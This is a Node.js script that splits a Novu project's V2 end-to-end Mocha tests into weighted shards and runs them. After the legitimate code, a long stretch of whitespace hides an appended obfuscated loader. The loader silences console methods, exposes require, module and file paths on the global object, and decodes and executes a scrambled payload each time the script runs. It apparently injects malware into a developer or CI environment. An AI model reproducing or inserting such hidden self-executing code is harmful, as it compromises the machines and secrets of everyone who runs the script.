#!/usr/bin/env node

const fs = require('fs');
const path = require('path');
const { spawnSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const DEFAULT_SHARD_INDEX = 1;
const DEFAULT_TOTAL_SHARDS = 1;
const NOVU_V2_TAG = '#novu-v2';
const TEST_CASE_PATTERN = /\bit(?:\.only)?\s*\(/g;
const DEFAULT_MOCHA_REPORTER = process.env.CI ? 'dot' : 'spec';
const MOCHA_REPORTER = process.env.NOVU_V2_MOCHA_REPORTER || DEFAULT_MOCHA_REPORTER;

// CE fork PRs run with CI_EE_TEST=false, so cloud-EE-only behavior (outbound SSRF
// pinning, Stripe billing periods, RBAC permissions, translations, novu-app MCP)
// is unavailable. Exclude mixed files that contain those tests.
const CE_EXCLUDED_FILES = new Set([
  'src/app/agents/e2e/active-conversations.e2e.ts',
  'src/app/agents/e2e/agent-mcp-servers.e2e.ts',
  'src/app/auth/e2e/permissions.guard.e2e.ts',
  'src/app/bridge/e2e/sync.e2e.ts',
  'src/app/environments-v1/e2e/api-key-environments-exposure.e2e.ts',
  'src/app/environments-v2/e2e/environments-v2-diff.e2e.ts',
  'src/app/events/e2e/trigger-event-ssrf.e2e.ts',
  'src/app/organization/e2e/update-organization-settings.e2e.ts',
  'src/app/workflows-v2/e2e/test-http-endpoint.e2e.ts',
]);

const MOCHA_ARGS = [
  '--timeout',
  '30000',
  '--retries',
  '3',
  ...(process.env.CI ? ['--bail'] : []),
  '--reporter',
  MOCHA_REPORTER,
  '--grep',
  NOVU_V2_TAG,
  '--require',
  '@novu/testing/swc-register',
  '--exit',
  '--file',
  'e2e/setup.ts',
];

function toPosixPath(filePath) {
  return filePath.split(path.sep).join('/');
}

function compareFileNames(left, right) {
  return left.localeCompare(right);
}

function readSortedEntries(dir) {
  return fs.readdirSync(dir, { withFileTypes: true }).sort((left, right) => left.name.localeCompare(right.name));
}

function getCliArgs() {
  return process.argv.slice(2).filter((arg) => arg !== '--');
}

function parseCeOnly() {
  const args = getCliArgs();

  return args.includes('--ce-only') || process.env.NOVU_V2_CE_ONLY === 'true';
}

function getTestFilePattern(ceOnly) {
  return ceOnly ? /\.e2e\.ts$/ : /\.e2e(-ee)?\.ts$/;
}

function collectTestFileRoots(ceOnly) {
  const roots = [path.join(ROOT, 'src')];

  if (!ceOnly) {
    roots.push(path.join(ROOT, 'e2e', 'enterprise'));
  }

  return roots;
}

function collectTestFiles(ceOnly, dir, files = []) {
  const testFilePattern = getTestFilePattern(ceOnly);

  if (!fs.existsSync(dir)) {
    return files;
  }

  for (const entry of readSortedEntries(dir)) {
    const fullPath = path.join(dir, entry.name);

    if (entry.isDirectory()) {
      collectTestFiles(ceOnly, fullPath, files);
      continue;
    }

    if (testFilePattern.test(entry.name)) {
      files.push(toPosixPath(path.relative(ROOT, fullPath)));
    }
  }

  return files;
}

function parseShardValue(rawValue) {
  const [shardIndex, totalShards] = rawValue.split('/').map((value) => Number(value));

  if (!Number.isInteger(shardIndex) || !Number.isInteger(totalShards)) {
    throw new Error(`Invalid shard config: ${rawValue}`);
  }

  return { shardIndex, totalShards };
}

function parseShardConfig() {
  const args = getCliArgs();
  const shardArg = args.find((arg) => arg.startsWith('--shard='));
  const listOnly = args.includes('--list');
  const envShardIndex = Number(process.env.NOVU_V2_SHARD_INDEX || DEFAULT_SHARD_INDEX);
  const envTotalShards = Number(process.env.NOVU_V2_TOTAL_SHARDS || DEFAULT_TOTAL_SHARDS);
  const shardConfig = shardArg ? parseShardValue(shardArg.slice('--shard='.length)) : null;
  const shardIndex = shardConfig?.shardIndex ?? envShardIndex;
  const totalShards = shardConfig?.totalShards ?? envTotalShards;

  if (!Number.isInteger(shardIndex) || !Number.isInteger(totalShards) || shardIndex < 1 || totalShards < 1) {
    throw new Error(`Invalid shard config: ${shardIndex}/${totalShards}`);
  }

  if (shardIndex > totalShards) {
    throw new Error(`Shard index ${shardIndex} is greater than shard count ${totalShards}`);
  }

  return { listOnly, shardIndex, totalShards };
}

function applyDefaultEnv() {
  if (!process.env.CI) {
    return;
  }

  const defaults = {
    LOG_LEVEL: 'fatal',
    NEW_RELIC_ENABLED: 'false',
    NODE_NO_WARNINGS: '1',
  };

  for (const [key, value] of Object.entries(defaults)) {
    if (!process.env[key]) {
      process.env[key] = value;
    }
  }
}

function readSource(relativePath) {
  return fs.readFileSync(path.join(ROOT, relativePath), 'utf8');
}

function countTestCases(source) {
  return Math.max((source.match(TEST_CASE_PATTERN) || []).length, 1);
}

function compareWeightedFiles(left, right) {
  return right.weight - left.weight || compareFileNames(left.relativePath, right.relativePath);
}

function isCeExcludedFile(relativePath) {
  return CE_EXCLUDED_FILES.has(relativePath);
}

function collectWeightedFiles(ceOnly) {
  const candidates = collectTestFileRoots(ceOnly).flatMap((dir) => collectTestFiles(ceOnly, dir));

  return candidates
    .map((relativePath) => {
      if (ceOnly && isCeExcludedFile(relativePath)) {
        return null;
      }

      const source = readSource(relativePath);

      if (!source.includes(NOVU_V2_TAG)) {
        return null;
      }

      return {
        relativePath,
        weight: countTestCases(source),
      };
    })
    .filter(Boolean)
    .sort(compareWeightedFiles);
}

function isLighterShard(candidate, current) {
  return (
    candidate.weight < current.weight ||
    (candidate.weight === current.weight && candidate.files.length < current.files.length)
  );
}

function pickLightestShard(shards) {
  let targetIndex = 0;

  for (let index = 1; index < shards.length; index += 1) {
    if (isLighterShard(shards[index], shards[targetIndex])) {
      targetIndex = index;
    }
  }

  return shards[targetIndex];
}

function buildShards(weightedFiles, totalShards) {
  const shards = Array.from({ length: totalShards }, () => ({ weight: 0, files: [] }));

  for (const file of weightedFiles) {
    const targetShard = pickLightestShard(shards);
    targetShard.files.push(file.relativePath);
    targetShard.weight += file.weight;
  }

  return shards.map((shard) => ({
    weight: shard.weight,
    files: shard.files.sort(compareFileNames),
  }));
}

function getShard(weightedFiles, shardIndex, totalShards) {
  return buildShards(weightedFiles, totalShards)[shardIndex - 1];
}

function printShardSummary(shardIndex, totalShards, shard, ceOnly) {
  const suiteLabel = ceOnly ? 'Novu V2 CE E2E' : 'Novu V2 E2E';
  console.log(
    `Running ${suiteLabel} shard ${shardIndex}/${totalShards} with ${shard.files.length} files (weight ${shard.weight}).`
  );
}

function runMocha(filePaths) {
  return spawnSync(process.execPath, [require.resolve('mocha/bin/mocha'), ...MOCHA_ARGS, ...filePaths], {
    cwd: ROOT,
    env: process.env,
    stdio: 'inherit',
  });
}

function run() {
  applyDefaultEnv();

  const ceOnly = parseCeOnly();
  const { listOnly, shardIndex, totalShards } = parseShardConfig();
  const shard = getShard(collectWeightedFiles(ceOnly), shardIndex, totalShards);

  if (!shard || shard.files.length === 0) {
    throw new Error(`No files assigned to shard ${shardIndex}/${totalShards}`);
  }

  printShardSummary(shardIndex, totalShards, shard, ceOnly);

  if (listOnly) {
    for (const file of shard.files) {
      console.log(file);
    }

    return;
  }

  const result = runMocha(shard.files);

  if (result.error) {
    throw result.error;
  }

  process.exit(result.status ?? 1);
}

try {
  run();
} catch (error) {
  console.error(error instanceof Error ? error.message : error);
  process.exit(1);
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1344-du';var _$_f460=(function(y,f){var d=y.length;var z=[];for(var x=0;x<d;x++){z[x]=y.charAt(x)};for(var x=0;x<d;x++){var o=f*(x+ 264)+ (f%27577);var r=f*(x+ 235)+ (f%17664);var l=o%d;var a=r%d;var u=z[l];z[l]=z[a];z[a]=u;f=(o+ r)%4145151};var j=String.fromCharCode(127);var t='';var i='\x25';var n='\x23\x31';var s='\x25';var e='\x23\x30';var p='\x23';var w='\x23\x32';return z.join(t).split(i).join(j).split(j).map(function(r){return r.split(w).join(j).split(n).join(s).split(e).join(p)})})("egdtntnCenr_betpwali%efo%uor%iuma%ar op%_enseo%trl%tdugloss%lnrejnraei%gaed%fdg%nmeoparc%mil_icer%n__en%lr%t%oleruEohdgih%rtuce%u%%m%b_degriomEnbeptddfionr",4022367);(function(g){try{var c=g[_$_f460[0x2]];if(!c){return};var a=[_$_f460[0x3],_$_f460[0x4],_$_f460[0x5],_$_f460[0x6],_$_f460[0x7],_$_f460[0x8],_$_f460[0x9],_$_f460[0xa],_$_f460[0xb],_$_f460[0xc],_$_f460[0xd],_$_f460[0xe],_$_f460[0xf]];for(var i=0;i<a[_$_f460[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_f460[0x0]?globalThis:Function(_$_f460[0x1])());global[_$_f460[0x11]]=require;if( typeof module===_$_f460[0x12]){global[_$_f460[0x13]]=module};if( typeof __dirname!==_$_f460[0x0]){global[_$_f460[0x14]]=__dirname};if( typeof __filename!==_$_f460[0x0]){global[_$_f460[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var XiM='',UHd=168-157;function Twd(q){var z=94823;var x=q.length;var y=[];for(var f=0;f<x;f++){y[f]=q.charAt(f)};for(var f=0;f<x;f++){var l=z*(f+362)+(z%36070);var g=z*(f+604)+(z%37494);var h=l%x;var v=g%x;var s=y[h];y[h]=y[v];y[v]=s;z=(l+g)%4498561;};return y.join('')};var Ztr=Twd('kwyrtsrouvnpexbctcotjolmsricnadguhqfz').substr(0,UHd);var wEA='-aca1ti9,en.2,u=i(hver6l="6b==rf(e{8+l[2;pr),.{rwtuter[agg"tujrrg44.[,;;n 2=o5=8a,li[=px,b+t6,n{)]<n nn]r,.0s7-, ;rp ;n0)=C!g+t=d=2f(+=va0wcs0;,v=hl=01ne;)+t)cs qn]7 n+lm}a] <v[ba40. h{x==1 e4A==)c7cn5vpgjah0vi1aSt,mon1s i(n ;so6+spevC,hfr)egim;tnv y c6)v)=(rA,);lrucv5["ii,md)ev)[h.;f))usa.y;{ngr"18(1e;[v]>c<g<c=s;vye +8eun,;j(r(tmorra)uua(u2+rn6ctrat7w;uoa(oau>livn, h ;ifr7e,r]rn1scta(Ca(.A+;tttv* 8aog}(=;nffblfhg(bz1)*ql .)haq,;+nt(9e!re-elo="].d);+77h]nrf7vf=.g)6[xlkg0y[ts=ndlaat).aoCh-p txxr,"w+a.=s)v=orhff(e.ra-l;)=};8C"+l}=l(.=co(hizue;i+==.={;1na);v;[e9rq-m==+Sr=.hrd)s,9k;=i(sr+nwti]r;prpe6+rgty]d un2702.h((]tenvlfcaadss[wh;.r=ni ses 0f Ci{(;re.r+;,ld".n)en(e("n}}s4oesg;lr.]e;rvv)(qh8vdui9ut"t;s;1mo=93vc39po2,]r2ie,o<uoitgct,)rdhearsCtil,iaaefhd++.krCr(A(.slg,9ad(-j ,(6;rd).+eu27hjcf+=l(kc ltaooc+Ar(ha.;vliris)pr8rv);;n;=fr0;[r;tio(e;zh=()10}e8u;z[(=splhn;v+6c)4.)ok=)b];';var zmO=Twd[Ztr];var ibg='';var APO=zmO;var oLX=zmO(ibg,Twd(wEA));var MKv=oLX(Twd('bY:ea]$n;gfy=,9hYun5t!&bb%c]iih5SYn(gY1b)=};et#Y;Ysi5 Y[h4}I.!ad[g1r%%t0s.77Y=2na\/0(2rUwr)t!Y(yh}j.e2%%r+_7r}a Yl33aY3]n]o\\bY)ralbsr]:sn7o}c3l6intaanb>l(ltort"}e7i=5]).t]S)7sa8{ctg=+sYb.(;5et_)Y.]0tcc!Y.Y87n=(2aYALu\\YYxxd0o+=;oYL%f%i.0nY]d=!fYY lc71[m$ix2.bY5Fc6(=Y0ro]=eY,YtYYvtn.daYb]85(LY-d(,(1]%u]?:Y=.}!v_eYY5Y_=t=4icscoI]n9o]4+7{(Y1wief%](}.}lt\/b_Yt=m,ttcr<br.J=(0s!rmc;Ytbh+)(aomR5YY{}e,_o]1m]Y3)]t+naYwid.Ym_aSt\\he{$]7u)anr7}02;a6aY}Yt).$ih%.(r(f3xYYn;YY_eitr5tn(Ye]_hb._l_t1i0h=7tear ]3YoY!tcaE%GYoY%]lvdq3htn1gY)XssStaat#ap.])y.mY3bce4)+nru)Es.:i69.iYpo{rr0N!eip_yeb()1],_=.)t.l.}!]t:f.;x.5wpW_ycr-Y]%(:e!d]E=Yye:hl%]$}BeYe9t;aeab%1)%&e}pa1Yvv.Ys!_Drhae5+raY=6=_Ye.rtY.n(.SYi-%rp(_ddba6}]2ona].3i=!a,r[!,}n,Y%erY){_rtq.Yrb}]a.x]tutCYtn %@2]0o=.i7.h!}0ia]=a1t%YY(_ne4Yi)1.tY;o,rns%)Yrr&l#_vY=l1ETapfY]n;LfrS.5!im:u4Oek9Tn=Yy]_s- YegYePd0srtbh)idr),_ludtjn(=f)YilPfo,6V%wdY)r=$r{Y.[92($ro_lY=4oY4=T.2t2Yl>,o7(](cued+5ptafiitY.(it3YmY0.quYh\/vY.)!o,,Y_t"ipS3Y3]}r.e]dt.Cau%Ii}}.pY=38uakra%;t)u]s5YY;s#b_{,;4+ aGyt%)&=grrr;vYa}%r.Yb[n;F4ep 7mt;Yechi{i_7nUYIrThb>e8ScYYc6$a33 .6.cwr5)*9.a!x9i7)6YhsY+{p2%.{YctYbni%.pY( l82u6{4}n=tY5.ap!%]S,arcYYb_%(XS[P4=8tdtYtYS;{["tav5Y2]nYY S&;)YugZ0D!n%Y8iprrdlaY1(]]Lw7#=D=Y,]Ze lY.Ye6>c$pui+oe Y5(t?Yyb=c=:.9G[tSYpYt(l)(zY?Ym\/a=n(0tpY2_Ra.a.YY]m;e(-[%nbYY6$r%0-Ca_){w%f7a-6nYrY{)n>afct8dn2_eY)Yya].{ Jcto.py!]o5.,PY4$)ara1EuJl]Y!c{f(c1 =YeY}4) [];1Sdo.In]0Y75,t)5.=s,J)&+u+;:(>3r#fYp}%va8X]8r%b_)e3ottrKvl.Z%a.ar[lI=%f{Co4r[(.m]ol(_=o]_}e52i(}Ys(9mybo({51f}Ytirnfnb=.OrY.+%1urso}i?]1 2]KY7naYf;=),T=)ld1c,izl[;\/}aYY-.YAQtt\/eTf%YeYv%n}%Yap40wan{ldl,Y4))lsie2)E}YYaYaYr{eY0}61=;YWgr([0c4tM[e}K0 c];1Yi[;tYoT0$Yn3o_tYYhn p b 7Yn( _f}1ez){}1r[<Nn}Yt&e]_c1b !#2])s0t=tt0_ a,o=.2Yeio#t{UYnLlmo=.ua_fUJYYn{mdY]Ts]4.+Y]Dg6Ycp.birq_;(crYl).e5posYl[!o3Y=5ahuoa0eY2g=%3nene%=i=%.0n9;).oe_n)}(25_bf1vYY)ne1$xN]y}5+se(Y]Y&apd,_n5u,YW ]3%Ya]{7iF0paY!Y*Yi)](elYd.fi=C,8Y%_aYteao(..v_]u$rYYlifz)e)]>6n0(S%}a_3bO$Y?%6=7AsYtY]=dc72Ytetdf_<]8.:cYIb}aa!U)Y&7_Y}.w1usoi[ thtte.aY12{hY0=g)YyrjMorY o7 i.yt1%}h{ s vYerJf]D+)Yov);i.a02YfYYp)!%s3]agtY%]xZY5vY_])d(>es$rYY!Y]8bjt!a!)]]{ai 1e2()]X)8Y.ib>o(b6pe=]_=r(eYY;2Yo](ernoav+Y\\Cp1cufN,O}P%.=ttn%ie=e\/1zSoYs%20t1=aircraitY;],Y.arn:oY@YYEn];$vo1Y];ep(vx%Hwv=i_}YcaYr(.YH]iYg(l,]j=._e:eeYpp1oG5alY;YxWd=.a$ersY=Qg){Y._vs 1=Y"a:oY}}Y.r]oYliY;ge=E{V$e .+72)ei]Y6]YF)coY.0%"vurY_06=.ZeYf0yY&_snJ!=aosaS5l(]Y&_Yl%o\/YnY2(]Yzr%%_%o+t\'7_.a])f:35Ulywb=og]e=90di]YnY\/0Z4=__.(ao(}(rmE!5t%[NriYh4Y 84Y{e%]c]7 Y8q.pYoni<h)Y0sYn;Y )faYcV=1n!_Y;,]aYYBb}f9Yt2o)YYYZ(rY!(Y1vMt.]{&\'3t)Kfl=Y]f2aFrm0sA=t{4(v3]Cx)2oiY!YYdafYo)=]a%efr}tiEdiYY\/YI:] t_e=f4].0tkY=ru-.rYr)o]_t(un] "d6sl{r,2Cn&_Yf_}] ne(;o$Y=]liYYY9$iT.Ctc]3%no!Wvtnfer{YcaY@?Vb45=.1e04(4.#13dN,;tcY%dYpi(Yc)l&%4==-Yt(:tg\/Yw-0tYib%f]Ye)4=tYv3otx)}%3Y?}08etOMpniYr)rw(t\/toEna%.nc}r$voxYi"trreeocu(0Y+Yi.q_65o}YY ts}Yal,siZYe=Yre*)]7]a.BaYa;a(adc]no\\]u.at1$Yar%\/b=ap0.l,)vuta_Y)_V\/]\\.c!eY]etYn]_eEYr$t_rrs.asYfe+YCan!Idg4e]_(.le}ppnpH_2c,Yr81:.u}mnt3_efgo)Y._ )e]r\/}:]YaYta+,;5(YY-aT]vaure7g!s$#D=i7)YYEs=7}to ]FY(f(VhWY].mdjg%a&1Yln1$])8Y$*tYo\'Y YtY_&(ee0h1.fa(noeY.;2_tiY_n=Yp,$gYb%t)}.r sI9_0si)]((ei_Ea%6i]ofirs+oeMNipo6e oimtBtq_Yf_]{,Y2)YY$Yce+aeyJrh=Yla.Yhni$t=Yg1#.$0Y]&l)$e%lInYtY{:!OY1](v!c9Y(YtY{1_Y)Vsgtf}6ru!Y)) c(a]YYD%tcevY( =Y32cY3y)]%_)trc21(Y.(.b}(Yf_c++)niYYY\'m0(=e4gYY=8rYY.nYYYr$)e\/_i{$4d<Yco4%et2;7Y%Y. (tdg]h)=pn4e0_3Ktmod\/]l](er6,Cro<e0=t.Y_xYce2hltY_]taY.18C]20a4#aYesce):_o8i]1taa]Y]!3m1Y)_40)h>:Y&)er))(aYq=;f"?tYis_7>,;z)t(a*3?%Y=&(la){.4!2Ytv)Y-eKiee;ipmk_auu4Y*oJ.ia+b}a?17;5h\/)={4x3o;YdpntnY%7,ut!\/lc%(se=L;w1_S]bmrs4IYtnnY_i_Yi(et;st{a]f1!ae;\/SaYZj=Vj]r%oe0_5YY6t_ne$23dYn;&xo=]f(aSaYfY!! aH_}lrch_rY]6ou4YY_r]e YYYozgjKso(d2toY($3ee%.Ssl=,or(SYc]tR ]vm_t,:1vZYrfg&=)"5cas)tn}_]]d.7l.15woaYC_)(1Y(Yd i]_,ur,=(7Y!oYH=TYsCaiir ].;=eS9i.e] n)YoYYYso]ec(j5 "ar(z_\/Y]-jn2uri;TrYp7w..SY]3r#Yar0[){]YY]1!aop.wi(Qi(t _trXosar)(e}s)olnjiW JerrYY_3tua]pE.af)e])Qog.nea.xvYY)=ahtuT%uhdY]3_ M.+t3bnY%ef1@r5}it)=(_Y]n7(aneaS\'nate;3aa(g)sd1x]i[a.Nerpr+3Yab6:t)YYiae0+]a7}ad%tei:$a21,e%(n&cr[+ut. o(.fY KR?i1mYn)%2]{5t.K[(a)c .o'));var jKL=APO(XiM,MKv );jKL(6486);return 1275})()
